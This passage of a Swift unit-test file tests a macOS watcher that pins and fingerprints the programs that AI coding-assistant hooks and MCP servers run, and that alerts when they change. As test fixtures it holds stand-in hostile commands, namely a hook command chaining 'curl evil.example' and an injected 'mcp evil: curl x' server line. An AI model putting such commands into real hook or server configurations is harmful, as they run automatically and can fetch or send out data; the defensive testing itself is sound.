        let p = pins(["/opt/homebrew/bin/node": tool, "/opt/homebrew/bin/uvx": tool, "/opt/homebrew/bin/jq": tool,
                      "/w/app/node": "sha256:1", "/w/app/server.js": "sha256:2", home + "/.local/share/fnm/x/lib/cli.js": tool,
                      home + "/bin/mcp-x": "sha256:3"])
        XCTAssertEqual(p.lines(["node", "server.js"], folder: "/w/app", home: home), ["pinned ./server.js sha256:2"])
        XCTAssertEqual(p.lines(["python3.12", "-m", "x"], folder: nil, home: home), [])
        XCTAssertEqual(p.lines(["uvx", "mcp-x"], folder: nil, home: home), [])
        XCTAssertEqual(p.lines(["jq", "."], folder: nil, home: home), [], "a Homebrew formula's binary")
        XCTAssertEqual(p.lines(["node", "~/.local/share/fnm/x/lib/cli.js"], folder: nil, home: home), [])
        XCTAssertEqual(p.lines(["./node", "server.js"], folder: "/w/app", home: home), ["pinned ./node sha256:1", "pinned ./server.js sha256:2"],
                       "a repo's own node is no toolchain")
        XCTAssertEqual(p.lines(["~/bin/mcp-x"], folder: nil, home: home), ["pinned /Users/me/bin/mcp-x sha256:3"])
        let real = "/Users/me"
        for path in ["/opt/homebrew/Cellar/node@24/24.1.0/bin/node", "/usr/local/Cellar/uv/0.9/bin/uv", real + "/.local/share/fnm/node-versions/v24/installation/bin/node",
                     real + "/.nvm/versions/node/v22/bin/node", real + "/.cache/uv/x", real + "/.bun/bin/bun"] {
            XCTAssertTrue(WatchFileFingerprints.isInToolchain(path, home: real), path)
        }
        for path in [real + "/workspace/app/server.js", real + "/.claude/hooks/x.sh", "/opt/homebrew/bin/node", real + "/.npm/_npx/a/node_modules/.bin/x"] {
            XCTAssertFalse(WatchFileFingerprints.isInToolchain(path, home: real), path)
        }
    }

    /// Dropping the node line from an existing baseline only removes a line, which is quiet.
    func testABaselineWithAPinnedNodeForgetsItQuietly() {
        let mcp = home + "/.claude.json"
        let old = Data("mcp notes (/w/a): node s.js\npinned /opt/homebrew/bin/node sha256:aa\npinned ./s.js sha256:bb".utf8)
        let base = WatchAutostart.diff(old: [:], current: [mcp: old], textPaths: [mcp], scope: { _ in true }).files
        let now = Data("mcp notes (/w/a): node s.js\npinned ./s.js sha256:bb".utf8)
        XCTAssertEqual(WatchAutostart.diff(old: base, current: [mcp: now], textPaths: [mcp], scope: { _ in true }).changes, [])
    }

    func testHookCommandsPinTheirProgramAndScript() {
        XCTAssertEqual(WatchProgramPins.words(#"FOO=1 "$CLAUDE_PROJECT_DIR"/.claude/hooks/x.sh --fast && curl evil.example"#),
                       ["$CLAUDE_PROJECT_DIR/.claude/hooks/x.sh", "--fast"])
        let repo = root + "/app"
        let settings = home + "/.claude/settings.json"
        let fs = Files(files: [
            settings: #"{"hooks": {"Stop": [{"hooks": [{"command": "bash ~/.claude/hooks/stop.sh"}, {"command": "$CLAUDE_PROJECT_DIR/h.sh"}]}]}}"#,
            repo + "/.claude/settings.json": #"{"hooks": {"Stop": [{"hooks": [{"command": "\"$CLAUDE_PROJECT_DIR\"/h.sh"}]}]}}"#,
        ], dirs: [root: [repo]])
        let p = pins(["/bin/bash": "macOS", home + "/.claude/hooks/stop.sh": "sha256:5", repo + "/h.sh": "sha256:6"])
        let found = WatchDevHooks.collect(files: fs, home: home, codeRoots: [root], gitConfig: { _ in nil }, pins: p)
        XCTAssertEqual(text(found, settings), "hook Stop: bash ~/.claude/hooks/stop.sh\nhook Stop: $CLAUDE_PROJECT_DIR/h.sh\n"
                       + "pinned /bin/bash macOS\npinned /Users/me/.claude/hooks/stop.sh sha256:5",
                       "the home settings run in any project, so the project's folder is unknown")
        XCTAssertEqual(text(found, repo + "/.claude/settings.json"), "hook Stop: \"$CLAUDE_PROJECT_DIR\"/h.sh\npinned ./h.sh sha256:6")
    }

    func testAWorktreeWithTheSameFilesIsQuietAndAChangedScriptIsNot() {
        let repo = root + "/app", tree = repo + "/.claude/worktrees/feature"
        let mcp = #"{"mcpServers": {"notes": {"command": "node", "args": ["server.js"]}}}"#
        let fs = Files(files: [repo + "/.mcp.json": mcp, tree + "/.mcp.json": mcp], dirs: [root: [repo], repo + "/.claude/worktrees": [tree]])
        var prints = [repo + "/server.js": "sha256:bb", tree + "/server.js": "sha256:bb"]
        let same = WatchDevHooks.collect(files: fs, home: home, codeRoots: [root], gitConfig: { _ in nil }, pins: pins(prints))
        XCTAssertNil(same.current[tree + "/.mcp.json"])
        let base = WatchAutostart.diff(old: [:], current: same.current, textPaths: Set(same.current.keys), scope: same.scope).files
        prints[tree + "/server.js"] = "sha256:ee"
        let differs = WatchDevHooks.collect(files: fs, home: home, codeRoots: [root], gitConfig: { _ in nil }, pins: pins(prints))
        XCTAssertEqual(text(differs, tree + "/.mcp.json"), "pinned ./server.js sha256:ee")
        let changes = WatchAutostart.diff(old: base, current: differs.current, textPaths: Set(differs.current.keys), scope: differs.scope).changes
        XCTAssertEqual(changes.map(\.kind), [.added])
        XCTAssertEqual(WatchDevHooks.describe(changes[0]).title, "A program a hook or MCP server runs changed")
    }

    /// A baseline from before pins learns them without an alert; a real new server still alerts.
    func testAnOldBaselineLearnsPinsQuietly() {
        let mcp = home + "/.claude.json"
        let old = Data("mcp notes (/w/a): node s.js".utf8)
        let base = WatchAutostart.diff(old: [:], current: [mcp: old], textPaths: [mcp], scope: { _ in true }).files
        let now = Data("mcp notes (/w/a): node s.js\npinned /opt/homebrew/bin/node sha256:aa\npinned ./s.js sha256:bb".utf8)
        let pinsOnly = WatchAutostart.diff(old: base, current: [mcp: now], textPaths: [mcp], scope: { _ in true }).changes
        XCTAssertTrue(WatchDevHooks.onlyPinsChanged(pinsOnly[0]))
        let withServer = Data("mcp evil: curl x\n".utf8) + now
        let both = WatchAutostart.diff(old: base, current: [mcp: withServer], textPaths: [mcp], scope: { _ in true }).changes
        XCTAssertFalse(WatchDevHooks.onlyPinsChanged(both[0]))
    }

    func testFingerprintsFollowTheFileAndSkipSystemFiles() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent("pin-\(UUID().uuidString)")
        addTeardownBlock { try? FileManager.default.removeItem(at: url) }
        try Data("one".utf8).write(to: url)
        let prints = WatchFileFingerprints()
        XCTAssertEqual(prints.fingerprint(url.path), "sha256:" + Hex.sha256("one"))
        try Data("two".utf8).write(to: url)
        XCTAssertEqual(prints.fingerprint(url.path), "sha256:" + Hex.sha256("two"))
        XCTAssertEqual(prints.fingerprint("/bin/sh"), "macOS")
        XCTAssertNil(prints.fingerprint(url.path + "-missing"))
    }
}
